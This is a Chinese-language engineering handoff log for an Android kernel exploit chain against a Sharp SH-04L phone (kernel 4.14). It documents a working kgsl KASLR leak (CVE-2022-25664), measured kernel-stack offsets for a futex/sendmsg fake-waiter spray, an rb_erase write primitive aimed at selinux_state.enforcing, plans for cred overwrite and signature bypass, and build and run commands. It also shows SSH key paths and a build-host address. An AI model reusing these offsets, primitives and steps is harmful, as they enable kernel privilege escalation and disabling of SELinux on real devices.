# SH-04L 项目进度与交接（2026-12-13）

> 本文是**下次继续的唯一起点**。读完这一页就能接着干。
> 更细的技术推导见同目录 `LEAK-RESULT.md` / `INTEGRATION-REPORT.md`。

---

## 0. 一句话现状

**KASLR 泄漏彻底打通（6/6 次开机验证）；写原语已真实触发但目标地址/参数有误，触发即崩。
卡点回到 Star-sh04l 的 L1 问题，不是接入引入的。**

---

## 1. 环境（下次开工前确认）

| 项 | 值 |
|---|---|
| 设备 | SH-04L / 序列号 `357787090909137` / `4.14.190-perf #5` / Android 11 |
| adb | `C:\Tools\platform-tools-latest-windows\platform-tools\adb.exe` |
| 构建机 | `ricewine@192.168.159.128`（Ubuntu 22.04 / 12 核 / 15 GB） |
| SSH 私钥 | `D:\Google\dsh-ssh\sh04l_kbuild_key`（`cd` 到该目录再用相对路径，否则 Windows ssh.exe 解析失败） |
| 共享目录 | Windows `D:\Google\` ↔ Linux `/mnt/google/`（双向实时） |
| NDK | `~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang` |
| 符号表 | `~/sym/kernel.elf`（125,751 符号，由 `kernel_extract.bin` 经 vmlinux-to-elf 恢复） |
| Kagerou 源码 | `D:\Google\Sharp\kagerou\Kagerou-main\poc\` |

> ⚠ `kernel.elf` 在 `~/sym/` 下，用 `nm` 前必须 `cd ~/sym`，
> 否则 `nm kernel.elf` 静默返回 0 行（不是文件损坏）。

**收工时的验证快照（2026-12-13 20:05）**

```
SSH OK
kernel.elf: 47,928,582 bytes / 125,751 symbols
ffffff8009816b08 t ashmem_fops
ffffff8008083c80 t el0_svc
ffffff80097aa298 t kgsl_syncsource_fence_ops
NDK r25c OK
设备 357787090909137 online, Enforcing, 状态干净
```

**设备连接**
```bash
adb devices          # 应看到 357787090909137	device
```

**SSH 连接（注意先 cd）**
```bash
cd /d/Google/dsh-ssh && ssh -i ./sh04l_kbuild_key \
  -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null ricewine@192.168.159.128 '<cmd>'
```
> ⚠ 用 `SSH="ssh -i ..."` 变量再 `$SSH` 会丢引号导致认证失败，必须直写。

---

## 2. 已完成（可复用的成果）

### 2.1 kgsl KASLR 泄漏 —— 完全可用 ✅

| 文件 | 作用 |
|---|---|
| `CVE-2022-25664/kgsl25664-dump` | 泄漏工具（`KERNEL_4`），带 `DUMP_OBJECT`/`DUMP_REGION`/`MAX_TRIES` |
| `CVE-2022-25664/slide_kgsl.c` | slide 计算（纯数学 + 双锚点自检） |
| `CVE-2022-25664/src/` | 改造后的上游源码（`adreno_kernel.c.orig` 为原版备份） |

**核心公式（已验证 6 次开机）**
```
anchor_808sh = 0xffffff8008080000 + 0x172a298   (kgsl_syncsource_fence_ops)
slide        = leaked_ops - anchor_808sh + 0x800          ← 必须 2MB 对齐
kbase        = 0xffffff8008080000 + slide
```

**实测记录**

| boot | 泄漏 ops | slide |
|---|---|---|
| 1 | `ffffff981dda9a98` | `0x1814600000` |
| 2 | `ffffff80845a9a98` | `0x7ae00000` |
| 3 | `ffffff9f76fa9a98` | `0x1f6d800000` |
| 4 | `ffffff964d7a9a98` | `0x1644000000` |
| 5 | `ffffff9b0a3a9a98` | `0x1b00c00000` |
| 6 | `ffffff980fba9a98` | `0x1806400000` |

**使用流程**
```bash
adb shell 'cd /data/local/tmp && MAX_TRIES=30 ./kgslD 2>&1 | grep "ops address"'
# 拿去算 slide（须 2MB 对齐，否则 delta 变了）
```

> 刚重启后命中率低，建议先 `sleep 20` 再跑，`MAX_TRIES` 给到 25+。

### 2.2 SH-04L 设备配置 —— 已建好 ✅

`D:\Google\Sharp\kagerou\Kagerou-main\poc\src\devices\sh04l\`
- `target.h` —— 编译期常量、`SH04L_SYM()`、struct 偏移、`KSTACK_*` 宏
- `offsets.h` —— 运行时设备表条目 `"4.14.190-perf"`

已在 `src/devices/offsets.h` 注册（`#include "sh04l/offsets.h"`）。

### 2.3 修掉的 4 个真实 bug ✅

| # | 文件 | 问题 | 修法 |
|---|---|---|---|
| 1 | `main.c` | `do_stack_write(text_addr(SELINUX_ENFORCING_OFF))` 传偏移，`text_addr` 内部下溢 → 静默失败 | 改传 `SELINUX_ENFORCING`（已含 delta 的 image 地址） |
| 2 | `main.c` | 采样窗口 `0x198a0` 在 SH-04L 是 `compat_sys_rt_sigreturn`；`el0_svc` 在 `0x3c80` | `target.h` 定义 `KSTACK_SAMPLE_LO/HI_OFF=0x3800/0x4000` |
| 3 | `kstack.c` | 取 `r[22]` 当 task；SH-04L 上 x22 是用户态，**x28 才是 task_struct** | `KSTACK_TASK_REG=28` + 内核指针过滤 |
| 4 | `main.c` | `cred` 默认 `0x7d8` 是 5.x 值；4.14 是 `0x800`（`real_cred 0x7f8`） | 改用 `TASK_CRED_OFF`/`TASK_REAL_CRED_OFF` |

### 2.4 一个必须记住的反面发现 ⚠

**Star-sh04l 关于 `ASHMEM_FOPS_OFF` 的"修正"是反的。**

```
ffffff8009816b08  t  ashmem_fops         → off 0x1796b08   ✅ 正确（kallsyms 直接给出）
ffffff8009795308  → drm_dmt_modes+0x198  ✗ 文档称的"真值"其实不是 ashmem_fops
```

本接入采用 **`0x1796b08`**。另：4.14 的 ashmem **无 `show_fdinfo`**，用 `release`（`0xce7368`）兜底。

---

## 3. 当前卡点：写原语触发即崩

### 3.1 现象

修好采样后，每次走到 `do_stack_write()`：
- 设备 < 5 s 内重启
- adb 掉线 → **20–25 s 自动回来**（不用长按电源键）
- 回来后 SELinux 仍 Enforcing

**对照实验**：采样失败（`no stable x22`）时设备毫发无伤 → 说明崩溃**确实来自写路径**，而不是采样。

### 3.2 意义

这是**进展**，不是退步：采样从「跑不起来」推进到「跑通并触发写」。
与 Star-sh04l 记录的 L1 卡点是同一位置（`chain+0x1d8`），区别是那边 25–35 s 看门狗、这边 <5 s 立即崩——按文档判据属于「链真的走到了」。

### 3.3 下次开工的第一件事

按顺序排查（都在 `fops.c` / `sendmsg_carrier.c`）：

**① 载体到底用了哪个？**
```bash
grep -n "USE_SENDMSG_ROUTE\|do_pselect_fake_lock_route\|do_sendmsg_fake_lock_route" \
  src/core/*.c src/core/*.h
```
SH-04L 的 pselect 载体**已证明结构性够不到 waiter**（差 0x160，见 Star-sh04l
`docs/03-pselect-cannot-reach-waiter.md`）。若还在走 pselect，必须先切 sendmsg。

**② mode 7 在 4.14 上语义对不对？**
```bash
grep -n "pselect_custom_write" src/core/*.c
```
入口是 `do_stack_write(target)` → `set_pselect_write_mode(target, 0, 7)`。
`fops.c:319`、`sendmsg_carrier.c:129` 有 mode 分支，确认 7 这个值是否被正确消费。

**③ `use_self_owner()` 还是 `init_task`？**
```bash
grep -n "use_self_owner\|OWNER_SELF" src/core/main.c
```
用 `init_task` 当 owner 会改全局 `init_task.pi_waiters`（Star-sh04l 推测这是真机活锁原因）。

**④ 写入值是否真能写出 0？**
`do_stack_write` 里 `value=0, mode=7`。4.14 的 `rb_erase` 写原语有两种形态
（写 0 / 写任意值），确认 mode 7 对应哪一种。

### 3.4 排查手法建议

用 `SKIP_CHAIN` 风格的开关做二分：

| 想验证 | 做法 |
|---|---|
| 采样对不对 | `KSTACK_REGS=1` 看 `x28` 是否稳定内核指针（**已确认 ✓**） |
| 载体是否落地 | 加打印，看 `T`（栈顶）和 `waiter->lock` 落点 |
| 写到哪 | 先用 `--stack-probe`（写 boot_id，可读回验证）而非直接写 selinux |

**崩溃前一定要把日志落盘**：
```bash
adb shell 'cd /data/local/tmp && (ENV=... ./gl04 --stack-probe > t.log 2>&1 &); sleep 20; cat t.log'
```
后台跑 + 重定向，否则 adb 掉线时日志全丢。

---

## 4. 未来目标与路线

### 4.1 总目标
```
临时 root → SELinux Permissive → 加载 KernelSU LKM（重启即失效）
```

### 4.2 分阶段

| 阶段 | 目标 | 判据 | 状态 |
|---|---|---|---|
| A | kgsl 泄漏求 slide | slide % 2MB == 0 | ✅ 完成 |
| B | kstack 采样定位 task | `x28` 稳定内核指针 | ✅ 完成 |
| C | PI 链干净执行（L1） | `sched ret=0` 且不崩 | ❌ **当前** |
| D | `rb_erase` 写原语（L3） | 能写出可控值 | ⬜ |
| E | `selinux_enforcing = 0` | `getenforce` → Permissive | ⬜ |
| F | `cred` 提权 | `id` → uid=0 | ⬜ |
| G | 加载 KernelSU LKM | KernelSU 管理器识别 | ⬜ |

### 4.3 各阶段的实现要点

**C（PI 链干净执行）**
- 确认载体走 sendmsg
- 假锁 `wait_lock=0`、`owner=0` → 链应在 `rtmutex.c:600` 早退返回 0
- 参考 Star-sh04l 的 L1 定义：`put64(lock, 0x00, 0)`，不加 `rb_root`/`owner`

**D（写原语）**
- `rt_mutex_dequeue_pi(fake_task, fake_w0)` → `rb_erase_cached` → `rb_set_parent`
- 写 `fake_fops` 到 `ashmem_misc.fops`，之后 `open("/dev/ashmem")` 走假 fops
- 4.14 的两种形态：写 0（`pc = target-8|1`, `right=0`）/ 写任意值（`pc=value`, `right=target`）

**E（SELinux）**
- 目标 `selinux_state.enforcing` = `SH04L_SYM(0x2822308) + slide`
- 单字节写 0；注意这是**单字节敏感**目标，delta 错 0x800 会静默失败
- 验证：`getenforce` 或 `cat /sys/fs/selinux/enforce`

**F（cred）**
- `task->cred` / `task->real_cred` 指向 `init_cred`
- 4.14：`cred=0x800`、`real_cred=0x7f8`（**差 0x28，不是 8**）
- 还需处理 `cred->security`（SELinux blob），否则 `u:r:shell:s0` 不变

**G（KernelSU）**
- 需 `CONFIG_MODULE_SIG_FORCE=n` 或已签名的 LKM
- SH-04L 的 `MODULE_SIG_FORCE=y` —— 这是硬性障碍，需先 `kptr_restrict`/签名绕过
- Star-sh04l `docs/04-kernel-build-notes.md §7` 提到 AVB 是最终拦路虎

### 4.4 已知的硬性风险

| 风险 | 说明 |
|---|---|
| `CONFIG_MODULE_SIG_FORCE=y` | 自编译 LKM 加载不了，需绕过签名校验 |
| AVB / vbmeta 签名 | 改内核需重签，根证书在设备内，拿不到 |
| `kernel_phys_load` 未验证 | `0x80008000` 是猜测值，错则 physrw 静默失败（不崩） |
| 静默失败模式 | delta/偏移错不会崩，只会「写了没效果」——最难调 |

---

## 5. 文件清单

### 工作区（`D:\Google\Sharp\SH-04L_030000\android\`）

```
CVE-2022-25664/
├── HANDOFF.md              ← 本文
├── LEAK-RESULT.md          ← kgsl 泄漏的完整推导与跨开机验证
├── INTEGRATION-REPORT.md   ← 接入报告、4 个 bug 的修法
├── README.md               ← 源码提取说明
├── kgsl25664-4             ← 泄漏工具（基础版）
├── kgsl25664-dump          ← 泄漏工具（带 DUMP_OBJECT/DUMP_REGION）
├── slide_kgsl.c            ← 独立的 slide 计算（可移植）
├── src/                    ← 上游源码 + .orig 备份
└── snapshot/               ← 本次改动的 5 个源文件快照（md5 见下）
ghostlock-sh04l             ← 编译产物（可选 sh04l target）
```

### snapshot md5

```
cec035b9c6ee63492524264f536e49e0  kstack.c
4a6e83247384baf275b7a5a5842e33f7  main.c
c8932d92a012fe4c20dbf4eb8e50e346  offsets.h
55de7f73cef5c33866392e44f3f2c63c  slide_kgsl.c
7e0ec33955b2c5b0af11a5cf9a1e8ec7  target.h
```

### Kagerou 树改动

```
src/devices/sh04l/target.h      新增
src/devices/sh04l/offsets.h     新增
src/devices/offsets.h           改（加 include）
src/core/slide_kgsl.c           新增
src/core/main.c                 改（bug 1/2/4 + KSTACK_LO/HI）
src/core/kstack.c               改（bug 3 + 宏化）
```

---

## 6. 编译与运行

### 编译（零警告）

```sh
cd /d/Google/dsh-ssh && ssh -i ./sh04l_kbuild_key \
  -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null ricewine@192.168.159.128 '
P=/mnt/google/Sharp/kagerou/Kagerou-main/poc
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang
cd $P && $CC -O2 -Wall -Wextra -Wno-unused-parameter -Wno-sign-compare \
  -Wno-unused-function -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/slide_kgsl.c \
  src/core/fops.c src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c src/core/kstack.c \
  -o /mnt/google/Sharp/SH-04L_030000/android/ghostlock-sh04l'
```

> `kstack.c` **必须在 SRCS 里**（上游 Makefile 漏了它，
> `sendmsg_carrier.c` 依赖 `g_kstack_T`/`leak_current_x22`）。

### 运行

```bash
adb push ghostlock-sh04l /data/local/tmp/gl04
adb shell chmod 755 /data/local/tmp/gl04

# 模式
--leak-only       # 只泄漏，不写（安全）
--stack-probe     # 写 boot_id（可读回验证，较安全）
--selinux-write   # 写 selinux_state.enforcing（会崩）
--kstack-dump     # 只采样
```

### 恢复设备

```bash
for i in $(seq 1 40); do
  d=$(adb devices 2>/dev/null | grep -c "357787090909137	device")
  [ "$d" -gt 0 ] && { echo "back ~$((i*5))s"; break; }
  sleep 5
done
```

---

## 7. 下次开工检查表

- [ ] `adb devices` 能看到设备
- [ ] SSH 能连（`cd /d/Google/dsh-ssh` 后用相对密钥路径）
- [ ] `~/sym/kernel.elf` 还在（不在就重跑 vmlinux-to-elf）
- [ ] kgsl 泄漏能拿到 ops（`MAX_TRIES=30`）
- [ ] slide 能算出且 2MB 对齐
- [ ] 编译零警告
- [ ] **先读第 3.3 节**，从「载体是哪个」开始查

---

## 8. 给未来自己的提醒

1. **不要再改采样参数乱试** —— 曾加 `getrandom(NULL,0,0)` 导致直接 panic。
   采样已可用（`x28` 稳定），不要再动 `kstack.c` 的采样循环。

2. **star-sh04l 文档里的勘误本身可能有错** —— `ASHMEM_FOPS_OFF` 就是一例。
   任何偏移都拿 `nm ~/sym/kernel.elf` 复核。

3. **delta = -0x800 是 SH-04L 相对 808SH 的固定偏差**，与 KASLR 无关。
   所有符号换算必须走 `SH04L_SYM()`，直接 `KIMAGE_TEXT_BASE + OFF` 会漏掉。

4. **崩溃不等于失败** —— 采样失败设备不崩，写触发才崩，这正是判断「链走到了」的判据。

5. **日志必须落盘** —— 后台跑 + 重定向，adb 掉线时终端日志全丢。

---

## 12. 2026-12-13 晚间 追加进展

### 12.1 ⭐ 符号表 100% 验证通过（关键）

用**正确的 ELF 段映射**读取后，全部验证通过：

| 验证项 | 结果 |
|---|---|
| `init_task+0x808` | `"swapper"` ✅ |
| `init_task+0x650` pid/tgid | `0 / 0` ✅ |
| `init_cred` uid/gid/euid | `0 / 0 / 0`，usage=4 ✅ |
| `linux_banner` | `"Linux version 4.14.190..."` ✅ |

**⚠ 关键教训：不能线性映射读 ELF 数据**

```
[1] .kernel   VA 0xffffff8008080000  file 0x240     size 0x2063118
              ↓ 间隙 0x37c4e8（= .rela.dyn 大小）
[2] .kernel2  VA 0xffffff800a45f600  file 0x2063358 size 0x401210
[3] .bss      NOBITS 0xffffff800a860810           size 0x1000000
```

正确读法：按段表查 `file_off = sec_file + (va - sec_va)`。
线性推算 `0x240 + (va - base)` 会读到垃圾。

### 12.2 ⭐ 找到并修复一个真 bug：漏了 `-DUSE_SENDMSG_CARRIER=1`

之前所有编译命令都**没有**这个宏，导致 `fops.c` 走：

```c
#else
    int ret = select(PSELECT_ROUTE_NFDS, &in, &out, &ex, &timeout);   // pselect!
#endif
```

即 **pselect 载体**——它在 SH-04L 上已证明结构性够不到 waiter（差 0x160）。
**这很可能就是"写就崩"的直接原因。**

正确编译必须带：`-DUSE_SENDMSG_CARRIER=1`

### 12.3 `selinux_enforcing` 偏移：三个来源冲突

| 来源 | 结论 | 依据 |
|---|---|---|
| SH-04L 设备 config | **+0** | `DISABLE=n` + `DEVELOP=y` → enforcing 是首字段 |
| Star-sh04l 文档 | **+0** | SH-04L 真机实测 |
| OPPO PCKM00 (4.14.180) | +0x04 | 另一台设备，config 不同 |
| 808SH 镜像反汇编 | **+1** | `ldrb w22,[x21,#1]` + `add x0,x0,#0x308` |

**结论：对 SH-04L 采用 `+0`。**

808SH 反汇编出 `+1` 说明 808SH 的 `CONFIG_SECURITY_SELINUX_DISABLE=y`
（`disabled@0, enforcing@1`），**与 SH-04L 不同**。
这再次证明：**808SH Image 的代码细节不能直接套到 SH-04L**。

另发现 `selinux_is_enabled()` 读的是独立全局变量 `selinux_enabled`
（`0xffffff800a675420`），**不是** `selinux_state` 的字段。

### 12.4 `selinux_state` 在 .bss

`selinux_state = 0xffffff800a8a2308` > `.kernel2` 结束 `0xffffff800a860810`
→ 落在 `.bss`（NOBITS），**静态镜像里没有它的初始值**。
所以字段布局只能靠 config 推算或真机验证。

### 12.5 采样状态

- `sample_kstack_T()` ✅ **工作正常**：`T = 0xffffff800cf2be70`（= base + 0x3e70）
- `leak_current_x22()` ❌ 仍报 `no stable x22 (best=0)`
- 修好后 `--stack-probe` 仍然崩 → 问题在写路径，不在采样

### 12.6 待办（下次）

1. 带 `-DUSE_SENDMSG_CARRIER=1` 重编后，再测 `--stack-probe`
2. `leak_current_x22` 的 `best=0` 需要再看：`KSTACK_REGS=1` 确认 x28 是否真的在窗口内被采到
3. 确认 `enforcing = +0`（写一次看 `getenforce`）

---

## 13. 2026-12-13 深夜：sendmsg 载体几何修正（重大）

### 13.1 ⭐ 发现：栈几何差 0x140

`sendmsg_carrier.c` 的 mode 7 用**硬编码**偏移，是给另一台设备写的：

```c
uintptr_t fl = T - 0x158;    // 假设 name = T-0x168
uintptr_t w0 = T - 0x138;
put64(name, 0x00, itask);    // waiter->task
put64(name, 0x08, fl);       // waiter->lock
```

而 SH-04L 实测 **name = T-0x2a8**（sendmsg `address[]` 落点）：

```
sys_sendmsg 0x90 → ___sys_sendmsg 0x190
  ctl      = sp+0x10 = T-0x350
  iovstack = sp+0x38 = T-0x328
  address  = sp+0xb8 = T-0x2a8   ← name[]
futex waiter = T-0x2d0
  waiter->task     = T-0x2a0 = name[0x08]
  waiter->lock     = T-0x298 = name[0x10]
  waiter->prio     = T-0x290 = name[0x18]
  waiter->deadline = T-0x288 = name[0x20]
  waiter 结束       = T-0x280 = name[0x28]
```

**差 0x140** → 写进去全是无关栈区 → 必崩。

### 13.2 已修（target.h 新增宏）

```c
#define SMC_NAME_BASE_FROM_T   0x2a8
#define SMC_OFF_TASK           0x08
#define SMC_OFF_LOCK           0x10
#define SMC_OFF_PRIO           0x18
#define SMC_OFF_DEADLINE       0x20
#define SMC_OFF_LOCKBASE       0x28   /* fake rt_mutex */
#define SMC_OFF_W0             0x48   /* fake top waiter */
#define SMC_FL_FROM_T          0x280
#define SMC_W0_FROM_T          0x260
```

`sendmsg_carrier.c` 全部改用这些宏。`name` 仅 128 字节，故
`w0.lock/prio/deadline` 落在 name[0x80] 之外，保持栈原值（rb_erase 只用 pi_tree）。

### 13.3 slide 双路径交叉验证成功 ✅

同一 boot 内：
- kgsl 泄漏 → `slide = 0x1ef2600000`，`kbase = 0xffffff9efa680000`
- perf 采样 ip `0xffffff9efa683c94` − 0x3c94 = `kbase` **精确一致**

**两条独立路径互证，slide 公式无疑问。**

快捷取 slide（不用等 kgsl）：
```bash
/data/local/tmp/gl04 --kstack-dump 2>&1 | grep -o "ip=0x[0-9a-f]*" | grep "c94"
# kbase = ip - 0x3c94;  slide = kbase - 0xffffff8008080000（应 2MB 对齐）
```

### 13.4 ❌ 新结论：崩溃在**载体层**，不在写原语

`STACK_BAIL=1`（owner=0，链应在 [9] 早退、完全不写）**实测仍然崩**。

```
STACK_BAIL=1 KASLR_SLIDE=<正确> ./gl04 --stack-probe  → 设备重启
```

推论：崩溃发生在
1. futex PI 触发路径本身，或
2. `sendmsg` 写入 waiter 字段时破坏了**仍在使用**的栈数据

→ **下一步要确认 `waiter` 在 SH-04L 上的真实位置**，而不是照搬 Star-sh04l 的 `T-0x2d0`。

### 13.5 下次的排查顺序

1. **先只发 sendmsg、不触发 futex**：确认栈写本身安全
2. `waiter` 真实位置：用 `perf` 采样 `rt_mutex_adjust_pi` 里的 `x25 = task->pi_blocked_on`
3. 若 waiter 位置确认为 T-0x2d0，则查 futex 时序（`CMP_REQUEUE_PI` 与 `sendmsg` 的先后）
4. `--leak-only` 已验证二进制 OK；`--kstack-dump` 采样 OK

### 13.6 编译命令（必须带两个宏）

```sh
-DTARGET_CONFIG_H=\"sh04l/target.h\" -DUSE_SENDMSG_CARRIER=1
```

漏掉 `USE_SENDMSG_CARRIER` 会静默退回 pselect 载体（SH-04L 上够不到 waiter）。

---

## 14. 深夜续：三层定位 + 两个关键修复

### 14.1 ✅ 三轮二分定位

| 测试 | 结果 | 结论 |
|---|---|---|
| `SKIP_SENDMSG=1` | 不崩 | futex 阶段安全 |
| `STACK_NOERASE=1 + STACK_BAIL=1` | 不崩 | sendmsg 栈写安全 |
| `STACK_NOERASE=1` 单独 | **崩** | 崩在 chain 的 [6]~[11] |
| `STACK_ZERO_WRITE=1` | 崩 | rb_erase 路径有问题 |

### 14.2 ✅ 反汇编确认 sendmsg 栈几何（我的布局是对的）

```
sys_sendmsg      sub sp, sp, #0x90
___sys_sendmsg   sub sp, sp, #0x190 ; add x29, sp, #0x140
                 sub x10, x29, #0x88      ← address 缓冲区
                 str x10, [x2]            ← msg_sys->msg_name
=> address = x29 - 0x88 = sp2 + 0xb8 = T - 0x2a8   ✓
```

**确认 `name = T-0x2a8`，与 Star-sh04l 一致。之前的布局修正是对的。**

### 14.3 ⚠️ 一个自己犯的错：slide 算错 0x100000

```
ip = 0xffffff974e883c94
kbase = ip - 0x3c94 = 0xffffff974e880000
slide = kbase - 0xffffff8008080000 = 0x1746800000
```

我一度写成 `0x1746700000`（差 1MB）→ target 偏 1MB → 崩。
**教训：`slide` 必须逐位核对 2MB 对齐，不能口算。**

### 14.4 ✅ 修复 1：rb_erase 的 parent 颜色必须为红

4.14 `rb_erase`：

```c
if (!tmp) {                                  // rb_left == 0
    pc = node->__rb_parent_color;
    parent = __rb_parent(pc);                // pc & ~3
    __rb_change_child(node, child, parent, root);   // *(parent+8) = child
    rebalance = __rb_is_black(pc) ? parent : NULL;
}
if (rebalance) __rb_erase_color(rebalance, root);   // 遍历 parent 的树 → 崩
```

`target-8` 低 3 位为 0（黑色）→ `rebalance=parent` → 拿 `boot_id-8` 当树根遍历 → 必崩。

**修法（已改 `sendmsg_carrier.c` STACK_ZERO_WRITE 分支）：**

```c
put64(name, SMC_OFF_W0 + 0x18, (pselect_custom_target - 8) | 1);  // 红色
```

### 14.5 修复 2：owner 不能用 init_task

`run_stack_probe` 默认 `OWNER_SELF=1` → 调 `use_self_owner()` → 采样失败 → 静默回退 `init_task`。

`init_task.pi_waiters` 是**全局**结构，`rb_erase` 动它会波及 idle 线程 → 崩。

**改用 `OWNER_SELF=0`**（owner = `empty_zero_page`，全零最安全）。

### 14.6 ❌ 但仍是崩（修复 1+2 后）

`OWNER_SELF=0 STACK_ZERO_WRITE=1` + 正确 slide → **仍崩**
`STACK_NOERASE=1` 单独 → **仍崩**

### 14.7 下一步的关键疑问

按 4.14 源码，`rt_mutex_adjust_prio_chain` 的 `orig_lock` 就是
`waiter->lock`（= 我们写的 `fl`），所以 `[6] lock == orig_lock` 应当早退。

**理论上 chain 根本走不到 [7] 的 rb_erase。但实测崩。**

所以下次要查的是：

1. `[537] next_lock != waiter->lock` 是否真的通过（`waiter->lock` 读到的值）
2. `[5] raw_spin_trylock(&lock->wait_lock)` 是否真在我们写的 `fl` 上
3. **waiter 在栈上的真实位置**是否真是 `T-0x2d0`（这是唯一还没实测的量）
4. `use_self_owner` 采样失败（`no stable x22`）是否影响了 `g_kstack_T`

### 14.8 新增调试开关（已编译进二进制）

| 变量 | 作用 |
|---|---|
| `SKIP_SENDMSG=1` | 只 futex 不发 sendmsg（验证 futex 安全） |
| `STACK_NOERASE=1` | pi_tree 自环，跳过 rb_erase |
| `STACK_BAIL=1` | owner=0，链在 [9] 早退 |
| `STACK_ZERO_WRITE=1` | 零写入形状（pc 已修为红色） |
| `OWNER_SELF=0` | 用 empty_zero_page 当 owner |
| `STACK_OWNER_ADDR=<addr>` | 指定 owner |

### 14.9 下次开工最先做的

**实测 waiter 的真实栈位置**——用 perf 在 `rt_mutex_adjust_pi` 里采
`x25 = task->pi_blocked_on`，确认是否 `T-0x2d0`。

这是唯一还靠"照搬 Star-sh04l"的量，也是当前所有崩溃最后的嫌疑点。

---

## 15. ⭐ 根因：KSTACK_T_OFFSET 错了 0x50（重大修正）

### 15.1 怎么发现的

`--kstack-dump` 同时打印采样点的 `sp` 和推算的 `T`：

```
[*] kstack samp ip=0x...3c94  sp=0xffffff801ea83ec0
[*] kstack: base=0xffffff801ea80000  T=0xffffff801ea83e70   ← 旧值
```

`sp = base+0x3ec0`，而旧 `T = base+0x3e70`（= 0x4000-0x190）。

**采样点就在 el0_svc 里，sp 已经等于 `base+0x4000-0x140`。**
说明 el0_svc 只压 S_FRAME `0x140`，不是 `0x140+0x10+0x40=0x190`。

### 15.2 修正

```c
// kstack.c
#define KSTACK_T_OFFSET (0x4000 - 0x140)   // 原为 -0x190
```

修正后实测：

```
sp = 0xffffff801bdb3ec0
T  = 0xffffff801bdb3ec0     ← T == sp ✓
```

### 15.3 由此得到正确的全部几何

T 现在等于「进入 sys_* 时的 sp」，于是：

```
sys_sendmsg  sub 0x90 → ___sys_sendmsg sub 0x190
  x29 = sp2+0x140 ; address = x29-0x88   → address = T-0x168
sys_futex    sub 0x70 → do_futex sub 0x1f0
  waiter = sp2+0xd0                      → waiter  = T-0x190
  waiter->task = T-0x160 = name[0x08]
  waiter->lock = T-0x158 = name[0x10]
```

与 Star-sh04l 的 `U-0x2a8` / `U-0x2d0`（U=base+0x4000）**完全等价**：
`U = T + 0x140`。

### 15.4 target.h 宏（最终版）

```c
#define SMC_OFF_TASK     0x08   /* T-0x160 */
#define SMC_OFF_LOCK     0x10   /* T-0x158 */
#define SMC_OFF_PRIO     0x18   /* T-0x150 */
#define SMC_OFF_DEADLINE 0x20   /* T-0x148 */
#define SMC_OFF_LOCKBASE 0x28   /* fake rt_mutex = T-0x140 */
#define SMC_OFF_W0       0x48   /* fake w0        = T-0x120 */
#define SMC_FL_FROM_T    0x140
#define SMC_W0_FROM_T    0x120
```

### 15.5 但仍崩（T 修正后）

`OWNER_SELF=0 STACK_ZERO_WRITE=1` + 正确 slide + 正确 T → 仍重启。

### 15.6 下次最该试的一步：`STACK_PRIO=120`

`rt_mutex_adjust_pi()` 开头有：

```c
if (rt_mutex_waiter_equal(waiter, task_to_waiter(task)))
    return;          // prio 相等 → 直接返回，不进 chain
```

我们默认 `STACK_PRIO=0`，与线程 nice/prio 不等 → 必然进 chain。
把 `STACK_PRIO` 设成 victim 的真实 prio（nice 19 → prio 139），
链可能在入口就返回，完全不动锁 —— 这是**验证"waiter 位置是否正确"的最佳探针**：

- 若 `STACK_PRIO=<真实prio>` 不崩 → waiter 位置对，问题在链体
- 若仍崩 → waiter 位置还不对

### 15.7 其它待查

1. `use_self_owner()` 采样失败（`no stable x22`）—— 但 `OWNER_SELF=0` 可绕过
2. `sched_setattr_tid(tid, nice)` 的 tid 是否是 waiter 线程
3. chain 的 `[6] lock == orig_lock` 理论上应早退，实测未早退 → 需确认
   `rt_mutex_adjust_pi` 传入的 `orig_lock` 到底是不是 `waiter->lock`

---

## 16. T 修正后的重新二分：崩溃点在 sendmsg 本身

### 16.1 结果（T 已修正为 0x4000-0x140）

| 测试 | 结果 |
|---|---|
| `SKIP_SENDMSG=1`（只 futex） | ✅ **完整跑完，设备存活** |
| `STACK_BAIL=1 STACK_NOERASE=1`（发 sendmsg，链早退） | ❌ **崩** |
| `STACK_PRIO=139`（链入口即返回） | ❌ 崩 |

`SKIP_SENDMSG` 的完整输出：

```
[*] pselect post-select +0ms ret=0
[*] pselect returned attempt=1 ret=0 errno=0 calls=0 success=0
[*] pselect route done calls=0 success=0 step=33 errno=0
[*] boot_id after n=37 hex=...
alive: 19.93
```

### 16.2 结论：futex 完全没问题，**发 sendmsg 就崩**

即使 `STACK_BAIL=1`（owner=0，链在 [9] 早退）+ `STACK_NOERASE=1`
（pi_tree 自环，rb_erase 跳过），**只要调用 `sendmsg_carrier_once()` 就重启**。

所以崩溃发生在 sendmsg 的**栈拷贝**阶段，而不是 PI 链。

### 16.3 下一个要查的点

`sendmsg_carrier_once()` 做的事：

```c
make_blocked_pair(fds);              // 阻塞 socketpair
unsigned char name[128]; memset(name,0,128);
static unsigned char payload[0x10000]; memset(payload,0x42,...);
iov[0].iov_base = payload; iov[0].iov_len = 0x10000;
namelen = 128;                        // mode 7
sendmsg(fd, &mh, 0);
```

可疑之处（按优先级）：

1. **`namelen=128` + iov 0x10000 的组合**：sendmsg 会先
   `move_addr_to_kernel(128B)` 拷到 address(T-0x168)，再 `import_iovec`。
   0x10000 可能在 iovstack 之外触发 `iov_iter` 的 kmalloc 路径。

2. **`make_blocked_pair` 让 sendmsg 阻塞**：阻塞点在 `unix_stream_sendmsg`，
   此时栈帧比 `___sys_sendmsg` 更深。如果我们的写入落点（T-0x168..T-0xe9）
   与**更深帧**冲突，就会破坏活跃数据。

3. **waiter 位置的最终确认**：`waiter = T-0x190` 覆盖 T-0x190..T-0x140。
   我们写 name[0x08]=T-0x160 等。如果 waiter 实际位置不同，
   写入就落在 futex 返回后的残留区 —— 理论上无害，但若 `do_futex` 帧
   还没完全弹出就会破坏。

### 16.4 建议的下一个实验（按成本排序）

1. **`namelen=32`**（不写满 128）：只写 name[0x00]..name[0x1f]，
   避开 name[0x28] 之后的 fake_lock/w0。若这样不崩 →
   说明是后半段写入越界/冲突。

